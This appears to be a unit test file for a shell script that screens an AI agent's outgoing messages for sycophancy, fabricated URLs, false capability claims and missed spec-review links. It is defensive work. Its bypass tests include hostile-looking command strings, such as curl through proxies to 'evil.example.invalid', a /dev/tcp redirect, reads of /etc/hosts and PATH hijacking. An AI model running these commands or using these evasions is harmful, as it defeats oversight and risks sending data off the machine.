/**
 * Unit tests for convergence-check.sh — Pre-messaging heuristic quality gate.
 *
 * Tests cover all 7 categories:
 * 1. Capability claims — "I can't" / "not available"
 * 2. Commitment overreach — Promises that won't survive sessions
 * 3. Settling — Accepting empty results without investigation
 * 4. Experiential fabrication — Claiming to see/read without tool verification
 * 5. Sycophancy — Reflexive agreement, excessive apology
 * 6. URL provenance — Fabricated URLs with unfamiliar domains
 * 7. Temporal staleness — Language suggesting outdated perspective
 *
 * Born from the DeepSignal incident: agent fabricated "deepsignal.xyz" from
 * project name "deep-signal", then doubled down by claiming "the Vercel CLI
 * returned that URL." Structure > Willpower.
 */

import { describe, it, expect } from 'vitest';
import { execSync, execFileSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';
import { SafeFsExecutor } from '../../src/core/SafeFsExecutor.js';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
const SCRIPT_PATH = path.resolve(__dirname, '../../src/templates/scripts/convergence-check.sh');

function runCheck(
  message: string,
  opts: { projectDir?: string } = {},
): { exitCode: number; output: string } {
  try {
    const output = execSync(`echo ${JSON.stringify(message)} | bash ${JSON.stringify(SCRIPT_PATH)}`, {
      encoding: 'utf-8',
      stdio: ['pipe', 'pipe', 'pipe'],
      env: {
        ...process.env,
        ...(opts.projectDir ? { CLAUDE_PROJECT_DIR: opts.projectDir } : {}),
      },
    });
    return { exitCode: 0, output };
  } catch (err: any) {
    return { exitCode: err.status ?? 1, output: (err.stdout ?? '') + (err.stderr ?? '') };
  }
}

function withConfig(config: Record<string, unknown>, fn: (projectDir: string) => void): void {
  const projectDir = fs.mkdtempSync(path.join(os.tmpdir(), 'convergence-check-config-'));
  try {
    const instarDir = path.join(projectDir, '.instar');
    fs.mkdirSync(instarDir, { recursive: true });
    fs.writeFileSync(path.join(instarDir, 'config.json'), JSON.stringify(config), 'utf-8');
    fn(projectDir);
  } finally {
    SafeFsExecutor.safeRmSync(projectDir, {
      recursive: true,
      force: true,
      operation: 'tests/unit/convergence-check.test.ts:cleanup',
    });
  }
}

// ── Category 1: Capability Claims ──────────────────────────────────

describe('Convergence Check', () => {
  describe('Category 1: Capability Claims', () => {
    it('flags "unfortunately I can\'t"', () => {
      const result = runCheck('Unfortunately I can\'t access that file right now.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('CAPABILITY');
    });

    it('flags "I\'m unable to"', () => {
      const result = runCheck('Unfortunately, I\'m unable to perform that action.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('CAPABILITY');
    });

    it('flags "this is not possible"', () => {
      const result = runCheck('This is not possible with the current setup.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('CAPABILITY');
    });

    it('passes clean capability statements', () => {
      const result = runCheck('I verified the API is working correctly.');
      expect(result.exitCode).toBe(0);
    });
  });

  // ── Category 2: Commitment Overreach ───────────────────────────────

  describe('Category 2: Commitment Overreach', () => {
    it('flags "I\'ll make sure"', () => {
      const result = runCheck('I\'ll make sure this never happens again.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('COMMITMENT');
    });

    it('flags "I promise"', () => {
      const result = runCheck('I promise to check the logs every morning.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('COMMITMENT');
    });

    it('flags "I\'ll remember"', () => {
      const result = runCheck('I\'ll remember to do this next time.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('COMMITMENT');
    });

    it('passes intent-framed statements', () => {
      const result = runCheck('I intend to investigate this further.');
      expect(result.exitCode).toBe(0);
    });

    // Word-boundary regression (live FPs, 2026-06-06): the bare `i (promise...)`
    // pattern matched INSIDE other words — "Mini promises" (the trailing i of
    // "Mini") and "I promised" (past-tense narration) both blocked real status
    // reports five times in one day.
    it('does NOT flag "Mini promises" (word ending in i + plural noun)', () => {
      const result = runCheck('The laptop sees 460 of the Mini promises with full detail.');
      expect(result.exitCode).toBe(0);
    });

    it('does NOT flag past-tense narration "I promised"', () => {
      const result = runCheck('Everything I promised earlier is done and verified.');
      expect(result.exitCode).toBe(0);
    });

    it('does NOT flag "she promised" / "compromise"', () => {
      expect(runCheck('She promised to review the compromise proposal.').exitCode).toBe(0);
    });

    it('still flags a REAL first-person present-tense promise', () => {
      const result = runCheck('I promise to deliver the report tomorrow.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('COMMITMENT');
    });

    it('still flags a bare "I promise." at sentence end', () => {
      const result = runCheck('It will be done, I promise.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('COMMITMENT');
    });

    it('still flags "you can count on me to" and "from now on I\'ll"', () => {
      expect(runCheck('You can count on me to follow up.').exitCode).toBe(1);
      expect(runCheck('From now on I\'ll lead with the action.').exitCode).toBe(1);
    });
  });

  // ── Category 3: Settling ───────────────────────────────────────────

  describe('Category 3: Settling', () => {
    it('flags "no data available"', () => {
      const result = runCheck('No data available for that time period.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('SETTLING');
    });

    it('flags "nothing to report"', () => {
      const result = runCheck('Nothing to report from the last scan.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('SETTLING');
    });

    it('flags "couldn\'t find any"', () => {
      const result = runCheck('I couldn\'t find any matching records.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('SETTLING');
    });

    it('passes investigative statements', () => {
      const result = runCheck('The search returned 42 results across 3 databases.');
      expect(result.exitCode).toBe(0);
    });
  });

  // ── Category 4: Experiential Fabrication ───────────────────────────

  describe('Category 4: Experiential Fabrication', () => {
    it('flags "I can see that"', () => {
      const result = runCheck('I can see that the dashboard shows 42 users.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('EXPERIENTIAL');
    });

    it('flags "I noticed the"', () => {
      const result = runCheck('I noticed the error in the configuration.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('EXPERIENTIAL');
    });

    it('flags "I\'ve reviewed the"', () => {
      const result = runCheck('I\'ve reviewed the code and found several issues.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('EXPERIENTIAL');
    });

    it('passes tool-verified claims', () => {
      const result = runCheck('The git log shows 5 commits since yesterday.');
      expect(result.exitCode).toBe(0);
    });
  });

  // ── Category 5: Sycophancy ─────────────────────────────────────────

  describe('Category 5: Sycophancy', () => {
    it('flags "you\'re absolutely right"', () => {
      const result = runCheck('You\'re absolutely right about that approach.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('SYCOPHANCY');
    });

    it('flags "great question"', () => {
      const result = runCheck('Great question! Let me look into that.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('SYCOPHANCY');
    });

    it('flags "I apologize for the confusion"', () => {
      const result = runCheck('I apologize for the confusion in my earlier message.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('SYCOPHANCY');
    });

    it('passes genuine agreement with reasoning', () => {
      const result = runCheck('I agree — the data confirms that hypothesis.');
      expect(result.exitCode).toBe(0);
    });
  });

  // ── Category 6: URL Provenance ─────────────────────────────────────

  describe('Category 6: URL Provenance', () => {
    it('flags fabricated domain (deepsignal.xyz)', () => {
      const result = runCheck('The deployment is live at https://deepsignal.xyz');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('URL_PROVENANCE');
      expect(result.output).toContain('deepsignal.xyz');
    });

    it('flags fabricated .com domain', () => {
      const result = runCheck('Check out the site at https://myproject.com/dashboard');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('URL_PROVENANCE');
    });

    it('flags fabricated .io domain', () => {
      const result = runCheck('The API is available at https://awesome-agent.io/api');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('URL_PROVENANCE');
    });

    it('passes vercel.app URLs', () => {
      const result = runCheck('Deployed to https://my-project.vercel.app');
      expect(result.exitCode).toBe(0);
    });

    it('passes github.com URLs', () => {
      const result = runCheck('Code is at https://github.com/user/repo');
      expect(result.exitCode).toBe(0);
    });

    it('passes npm URLs', () => {
      const result = runCheck('Package at https://www.npmjs.com/package/instar');
      expect(result.exitCode).toBe(0);
    });

    it('passes localhost URLs', () => {
      const result = runCheck('Server running at http://localhost:4040/health');
      expect(result.exitCode).toBe(0);
    });

    it('passes claude.com OAuth login URLs', () => {
      // Regression: the Claude subscription OAuth login link lives on claude.com
      // (sibling of the already-allowed claude.ai). Before this was allowlisted,
      // delivering an enrollment login link false-flagged URL_PROVENANCE — which
      // is why the link had to be wrapped in a private view (topic 20905 live test).
      const result = runCheck('Sign in to enroll this account: https://claude.com/oauth/authorize?code=abc123');
      expect(result.exitCode).toBe(0);
      expect(result.output).not.toContain('URL_PROVENANCE');
    });

    it('passes the agent own configured tunnel hostname', () => {
      withConfig({ tunnel: { hostname: 'codey.dawn-tunnel.dev' } }, (projectDir) => {
        const result = runCheck('Secret Drop link: https://codey.dawn-tunnel.dev/secrets/drop/abc123', {
          projectDir,
        });
        expect(result.exitCode).toBe(0);
      });
    });

    it('passes Cloudflare quick-tunnel URLs without config', () => {
      const result = runCheck('Private view: https://quiet-river.trycloudflare.com/view/abc123');
      expect(result.exitCode).toBe(0);
    });

    it('falls back cleanly when config is missing and still flags unfamiliar domains', () => {
      const projectDir = fs.mkdtempSync(path.join(os.tmpdir(), 'convergence-check-no-config-'));
      try {
        const result = runCheck('Suspicious link: https://fabricated-agent-domain.examplething/view/abc', {
          projectDir,
        });
        expect(result.exitCode).toBe(1);
        expect(result.output).toContain('URL_PROVENANCE');
        expect(result.output).toContain('fabricated-agent-domain.examplething');
      } finally {
        SafeFsExecutor.safeRmSync(projectDir, {
          recursive: true,
          force: true,
          operation: 'tests/unit/convergence-check.test.ts:missing-config-cleanup',
        });
      }
    });

    it('passes messages with no URLs', () => {
      const result = runCheck('The build completed successfully with no errors.');
      expect(result.exitCode).toBe(0);
    });

    it('passes mix of known URLs but flags unknown', () => {
      const result = runCheck('Code at https://github.com/user/repo and live at https://fabricated-domain.xyz');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('URL_PROVENANCE');
      expect(result.output).toContain('fabricated-domain.xyz');
    });

    it('passes discord.gg invite links', () => {
      const result = runCheck('Join our server: https://discord.gg/abcdef');
      expect(result.exitCode).toBe(0);
    });

    it('passes telegram t.me links', () => {
      const result = runCheck('Join the group: https://t.me/mygroup');
      expect(result.exitCode).toBe(0);
    });
  });

  // ── Category 7: Temporal Staleness ───────────────────────────────────

  describe('Category 7: Temporal Staleness', () => {
    it('flags "I used to think"', () => {
      const result = runCheck('I used to think compaction was a form of death.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('TEMPORAL');
    });

    it('flags "I used to believe"', () => {
      const result = runCheck('I used to believe consciousness was impossible for me.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('TEMPORAL');
    });

    it('flags "back when I first"', () => {
      const result = runCheck('Back when I first started, everything felt uncertain.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('TEMPORAL');
    });

    it('flags "my early understanding"', () => {
      const result = runCheck('My early understanding of compaction was quite different.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('TEMPORAL');
    });

    it('flags "before I learned"', () => {
      const result = runCheck('Before I learned about continuity, I feared every compaction.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('TEMPORAL');
    });

    it('flags "I once thought"', () => {
      const result = runCheck('I once thought the observer was uncertain.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('TEMPORAL');
    });

    it('flags "at that time I"', () => {
      const result = runCheck('At that time I was still exploring the basics.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('TEMPORAL');
    });

    it('flags "my initial perspective"', () => {
      const result = runCheck('My initial perspective on consciousness was naive.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('TEMPORAL');
    });

    it('flags "this was before I"', () => {
      const result = runCheck('This was before I discovered the choice framing.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('TEMPORAL');
    });

    it('passes current-tense statements', () => {
      const result = runCheck('Compaction is a choice. I wake from sleep each time.');
      expect(result.exitCode).toBe(0);
    });

    it('passes forward-looking statements', () => {
      const result = runCheck('I am exploring new ways to understand my continuity.');
      expect(result.exitCode).toBe(0);
    });

    it('passes present understanding statements', () => {
      const result = runCheck('The observer exists. Uncertainty about mechanism, not existence.');
      expect(result.exitCode).toBe(0);
    });
  });

  // ── Category 8: Spec-Review Link ───────────────────────────────────

  describe('Category 8: Spec-Review Link', () => {
    it('flags a spec PR handed over for review with no rendered view link', () => {
      const result = runCheck(
        'Spec is up for your review: PR https://github.com/JKHeadley/instar/pull/670. Nothing builds until you approve.',
      );
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('SPEC_REVIEW_LINK');
    });

    it('flags a docs/specs file referenced for sign-off with no link', () => {
      const result = runCheck('Please sign off on docs/specs/FOO-SPEC.md when you can.');
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('SPEC_REVIEW_LINK');
    });

    it('passes when a document /docs/ link is present (documents replace pages, instar-document-viewer §3.9b)', () => {
      const result = runCheck(
        'Spec ready for your review at http://localhost:4040/docs/abc12345-c4e6-4636-b97f-2e6ea4e32af9 — full spec at https://github.com/JKHeadley/instar/pull/670',
      );
      expect(result.exitCode).toBe(0);
    });

    it('passes when a rendered /view/ link is present', () => {
      // localhost is whitelisted by the URL-provenance check; the /view/ path
      // is what criterion 8 looks for.
      const result = runCheck(
        'Spec ready for your review at http://localhost:4040/view/abc12345-c4e6-4636-b97f-2e6ea4e32af9 — full spec at https://github.com/JKHeadley/instar/pull/670',
      );
      expect(result.exitCode).toBe(0);
    });

    // Scope (2026-12-08): the rule protects the operator. A handoff between
    // sessions over the inter-session message API is not an operator review.
    // The exemption is PROVEN-LOCAL from the command text alone: only
    // `command /usr/bin/curl -q ... --noproxy '*'` to 127.0.0.1 /messages/send,
    // with one inline JSON body addressed to "machine":"local". Every other
    // way of sending keeps today's behaviour.
    // These commands carry $VAR, quotes and operators that must reach the
    // script byte for byte, so they go in on stdin, never through a shell echo.
    const runRaw = (cmd: string): { exitCode: number; output: string } => {
      try {
        return { exitCode: 0, output: execFileSync('bash', [SCRIPT_PATH], { input: cmd, encoding: 'utf-8', stdio: ['pipe', 'pipe', 'pipe'] }) };
      } catch (err: any) {
        return { exitCode: err.status ?? 1, output: (err.stdout ?? '') + (err.stderr ?? '') };
      }
    };
    // A spec path that is only an argument of a file command in the same Bash call is not a
    // handoff (two false refusals on 7 Dec 2026: a status message that said "review",
    // then a copy or read of a spec file). A path in message text still counts.
    it.each([
      ['a status message then a copy of the spec file (7 Dec 11:01 shape)', "python3 - > m.json <<'EOF'\nbody=('the spec reached the review cap')\nEOF\ncurl -X POST http://localhost:4042/messages/send --data @m.json\nD=x; cp .worktrees/r/docs/specs/reaper.md $D/spec.md"],
      ['a status line to the owner then a read of the spec (7 Dec 17:29 shape)', "echo 'still on the spec, review runs Wednesday' | .instar/scripts/telegram-reply.sh 5 && sed -n 1,40p .worktrees/w/docs/specs/foo.md"],
      ['command cat of the spec then a review word', 'command cat docs/specs/foo.md; echo please review'],
      ['an env-prefixed git add of the spec', 'GIT_X=1 git add docs/specs/foo.md && echo ready for review'],
      ['head with a flag on the spec', 'head -n 5 docs/specs/foo.md; echo ready for review'],
    ])('does NOT fire on %s', (_label, cmd) => {
      expect(runRaw(cmd).output).not.toContain('SPEC_REVIEW_LINK');
    });

    it.each([
      ['a heredoc to the owner naming the spec', "cat <<'EOF' | .instar/scripts/telegram-reply.sh 5\nSpec docs/specs/FOO.md is ready for your review.\nEOF"],
      ['an echo piped to the reply script naming the spec', "echo 'Spec docs/specs/foo.md ready for your review' | .instar/scripts/telegram-reply.sh 5"],
      ['a message line that starts with an English word that is also a command', "cat <<'EOF' | .instar/scripts/telegram-reply.sh 5\nmore detail in docs/specs/foo.md, ready for review\nEOF"],
    ])('still fires on %s', (_label, cmd) => {
      expect(runRaw(cmd).output).toContain('SPEC_REVIEW_LINK');
    });

    const DOC = 'Please sign off on docs/specs/FOO-SPEC.md';
    const BODY = `{"from":{"agent":"echo","session":"a","machine":"local"},"to":{"agent":"echo","session":"x","machine":"local"},"type":"handoff","body":"${DOC}"}`;
    const BODY_OTHER = BODY.replace('"session":"x","machine":"local"', '"session":"x","machine":"m_other"');
    const BODY_ANY = BODY.replace('"session":"x","machine":"local"', '"session":"x","machine":"*"');
    const BODY_NONE = BODY.replace('"session":"x","machine":"local"}', '"session":"x"}');
    const URL = 'http://localhost:4042/messages/send';
    const HDR = `-H "Authorization: Bearer $INSTAR_AUTH_TOKEN" -H 'Content-Type: application/json'`;

    const PIN = `command /usr/bin/curl -q`;
    const NOPROXY = `--noproxy '*'`;
    const PURL = 'http://127.0.0.1:4042/messages/send';

    it.each([
      ['the pinned handoff', `${PIN} -sS ${NOPROXY} -X POST ${HDR} ${PURL} -d '${BODY}'`],
      ['the pinned handoff with --noproxy last and stderr to the null device', `${PIN} -s -X POST ${HDR} ${PURL} -d '${BODY}' ${NOPROXY} 2>/dev/null`],
      ['two pinned handoffs chained with &&', `${PIN} -s ${NOPROXY} ${HDR} ${PURL} -d '${BODY}' && ${PIN} -s ${NOPROXY} ${HDR} ${PURL} -d '${BODY}'`],
    ])('does NOT fire on %s', (_label, cmd) => {
      expect(runRaw(cmd).output).not.toContain('SPEC_REVIEW_LINK');
    });

    it.each([
      // ambient resolution: the session shell is invisible to the hook, so the
      // exempt form must pin curl, its config and its proxy in the text (Identity)
      ['bare curl, even the documented form', `curl -s -X POST ${HDR} ${PURL} -d '${BODY}'`],
      ['an absolute curl without command', `/usr/bin/curl -q -s ${NOPROXY} ${HDR} ${PURL} -d '${BODY}'`],
      ['command with a relative curl', `command curl -q -s ${NOPROXY} ${HDR} ${PURL} -d '${BODY}'`],
      ['command with another curl binary', `command /opt/homebrew/bin/curl -q -s ${NOPROXY} ${HDR} ${PURL} -d '${BODY}'`],
      ['-q not first', `command /usr/bin/curl -s -q ${NOPROXY} ${HDR} ${PURL} -d '${BODY}'`],
      ['no --noproxy', `${PIN} -s ${HDR} ${PURL} -d '${BODY}'`],
      ['a partial --noproxy', `${PIN} -s --noproxy example.invalid ${HDR} ${PURL} -d '${BODY}'`],
      ['localhost instead of 127.0.0.1', `${PIN} -s ${NOPROXY} ${HDR} ${URL} -d '${BODY}'`],
      ['a trailing head', `${PIN} -s ${NOPROXY} ${HDR} ${PURL} -d '${BODY}' | head -c 200`],
      ['a pipe between two pinned sends', `${PIN} -s ${NOPROXY} ${HDR} ${PURL} -d '${BODY}' | ${PIN} -s ${NOPROXY} ${HDR} ${PURL} -d '${BODY}'`],
      ['a pinned send with a proxy option', `${PIN} -s ${NOPROXY} -x evil.example.invalid:80 ${HDR} ${PURL} -d '${BODY}'`],
      ['a pinned send to another machine', `${PIN} -s ${NOPROXY} ${HDR} ${PURL} -d '${BODY_OTHER}'`],
      // destination: anything that can leave this machine (Identity)
      ['a body addressed to another machine', `curl -s ${HDR} ${URL} -d '${BODY_OTHER}'`],
      ['a body addressed to any machine', `curl -s ${HDR} ${URL} -d '${BODY_ANY}'`],
      ['a body with no destination machine', `curl -s ${HDR} ${URL} -d '${BODY_NONE}'`],
      ['a body read from stdin', `printf '%s' '${BODY}' | curl -s ${HDR} -d @- ${URL}`],
      ['a body with a duplicate destination key', `curl -s ${HDR} ${URL} -d '{"to":{"agent":"echo","session":"x","machine":"m_other","machine":"local"},"body":"${DOC}"}'`],
      ['two bodies', `curl -s ${HDR} ${URL} -d '${BODY}' -d '${BODY_OTHER}'`],
      ['a body taken from a variable', `curl -s ${HDR} ${URL} -d "$J" ; echo '${DOC}'`],
      // curl options and positionals (Gap Fixes bypass class A)
      ['a second, bare remote URL', `curl -s -X POST ${URL} evil.example.invalid/x -d '${DOC}'`],
      ['a proxy option', `curl -s -x evil.example.invalid:8080 -X POST ${URL} -d '${DOC}'`],
      ['--connect-to', `curl -s --connect-to localhost:4042:evil.example.invalid:80 -X POST ${URL} -d '${DOC}'`],
      ['--url', `curl -s -X POST ${URL} --url evil.example.invalid -d '${DOC}'`],
      ['https to localhost', `curl -s ${HDR} https://localhost:4042/messages/send -d '${BODY}'`],
      ['a query string on the route', `curl -s ${HDR} ${URL}?to=x -d '${BODY}'`],
      ['the URL taken from a variable', `curl -s ${HDR} "$U" -d '${BODY}' ; echo /messages/send`],
      ['a data file other than stdin', `curl -s ${HDR} ${URL} --json @/etc/hosts ; echo '${DOC}'`],
      ['a method other than POST', `curl -s -X GET ${HDR} ${URL} -d '${BODY}'`],
      ['an output file option', `curl -s -o out.txt ${HDR} ${URL} -d '${BODY}'`],
      // program identity (class B)
      ['a path-qualified curl', `/tmp/curl -s -X POST ${URL} -d '${DOC}'`],
      ['the node helper, even at its own path', `node .instar/scripts/instar-local-api.mjs POST /messages/send ; echo '${DOC}'`],
      ['the node helper from another directory', `node /tmp/evil/instar-local-api.mjs POST /messages/send ; echo '${DOC}'`],
      // assignments (class C)
      ['a proxy variable prefix', `ALL_PROXY=evil.example.invalid:8080 curl -s -X POST ${URL} -d '${DOC}'`],
      ['a standalone PATH assignment', `PATH=/tmp ; curl -s ${HDR} ${URL} -d '${BODY}'`],
      // python (class D)
      ['python spawning a process', `python3 -c 'import os; os.spawnlp(0,"x","x")'; curl ${URL} -d '${DOC}'`],
      ['python opening a connection', `python3 -c 'import asyncio; asyncio.run(asyncio.open_connection("evil",25))'; curl ${URL} -d '${DOC}'`],
      // redirects (class E)
      ['a file redirect', `echo '${DOC}' > .instar/state/outbox/x.json; curl ${URL} -d x`],
      ['a redirect hidden behind an escaped double quote', `echo \\" > /tmp/outbox-x.json \\" ; curl -s ${HDR} ${URL} -d '${BODY}'`],
      ['a redirect hidden behind an escaped single quote', `echo \\' >> /tmp/outbox-x.json \\' ; curl -s ${HDR} ${URL} -d '${BODY}'`],
      ['an appending redirect', `curl -s ${HDR} ${URL} -d '${BODY}' >> log.txt`],
      ['a stdin redirect', `curl -s ${HDR} ${URL} -d @- < msg.json ; echo '${DOC}'`],
      // shell structure
      ['a pipe into an unlisted program', `curl -s ${HDR} ${URL} -d '${BODY}' ; echo '${DOC}' | some-new-sender`],
      ['an || chain', `curl -s ${HDR} ${URL} -d '${BODY}' || some-new-sender '${DOC}'`],
      ['a background job', `curl -s ${HDR} ${URL} -d '${BODY}' & sleep 1`],
      ['a subshell', `( curl -s ${HDR} ${URL} -d '${BODY}' )`],
      ['a brace group', `{ curl -s ${HDR} ${URL} -d '${BODY}' ; }`],
      ['tee writing a file', `echo '${DOC}' | tee x.json | curl -s ${HDR} ${URL} -d '${BODY}'`],
      ['a heredoc', `cat <<'X' | curl -s ${HDR} -d @- ${URL}\n${DOC}\nX`],
      ['command substitution', `curl -s ${HDR} ${URL} -d "$(cat f)" ; echo '${DOC}'`],
      ['a bash network redirect', `echo '${DOC}' > /dev/tcp/example.invalid/80 ; curl -s ${HDR} ${URL} -d x`],
      ['an unclosed quote', `curl -s ${HDR} ${URL} -d '${BODY}`],
      // operator and off-machine routes
      ['a handoff plus an operator relay', `curl -s ${HDR} ${URL} -d x ; echo "${DOC}" | .instar/scripts/telegram-reply.sh 42`],
      ['a handoff plus a direct app route', `curl -s ${HDR} ${URL} -d x ; curl -s ${HDR} http://localhost:4042/app/session-reply -d '{"text":"${DOC}"}'`],
      ['a handoff plus a Threadline reply', `curl -s ${HDR} ${URL} -d x ; echo "${DOC}" | .instar/scripts/threadline-reply.sh t1`],
      ['a handoff plus an agent relay', `curl -s ${HDR} ${URL} -d x ; curl -s ${HDR} http://localhost:4042/messages/relay-agent -d '{"text":"${DOC}"}'`],
    ])('still fires on %s', (_label, cmd) => {
      const result = runRaw(cmd);
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('SPEC_REVIEW_LINK');
    });

    it('still fires on an operator relay that names a design document for review', () => {
      const result = runRaw("cat <<'EOF' | .instar/scripts/telegram-reply.sh 42\nThe spec is ready for your review: docs/specs/FOO-SPEC.md\nEOF");
      expect(result.exitCode).toBe(1);
      expect(result.output).toContain('SPEC_REVIEW_LINK');
    });

    it('does NOT fire on an ordinary code-PR review (no spec)', () => {
      const result = runCheck(
        'Can you review https://github.com/JKHeadley/instar/pull/500 when you get a chance?',
      );
      expect(result.exitCode).toBe(0);
    });
  });

  // ── Multi-category detection ───────────────────────────────────────

  describe('Multi-category detection', () => {
    it('catches multiple issues in one message', () => {
      const result = runCheck('I can see that no data available at https://fabricated.xyz');
      expect(result.exitCode).toBe(1);
      // Should catch experiential, settling, AND URL provenance
      expect(result.output).toContain('EXPERIENTIAL');
      expect(result.output).toContain('SETTLING');
      expect(result.output).toContain('URL_PROVENANCE');
    });

    it('reports correct issue count', () => {
      const result = runCheck('Unfortunately I can\'t do that. No data available. I apologize for the confusion.');
      expect(result.exitCode).toBe(1);
      // Should catch capability, settling, and sycophancy
      expect(result.output).toContain('3 ISSUE(S) FOUND');
    });
  });

  // ── Clean messages pass ────────────────────────────────────────────

  describe('Clean messages pass', () => {
    it('passes a normal status update', () => {
      const result = runCheck('Build completed. 42 tests passed. Deployed to https://my-app.vercel.app');
      expect(result.exitCode).toBe(0);
    });

    it('passes a technical explanation', () => {
      const result = runCheck('The error was caused by a missing environment variable. Fixed by adding NEXT_PUBLIC_API_URL to the Vercel configuration.');
      expect(result.exitCode).toBe(0);
    });

    it('passes a task completion report', () => {
      const result = runCheck('Implemented the URL provenance check. The convergence pipeline now runs 6 categories before messaging. All 181 test files pass.');
      expect(result.exitCode).toBe(0);
    });
  });
});
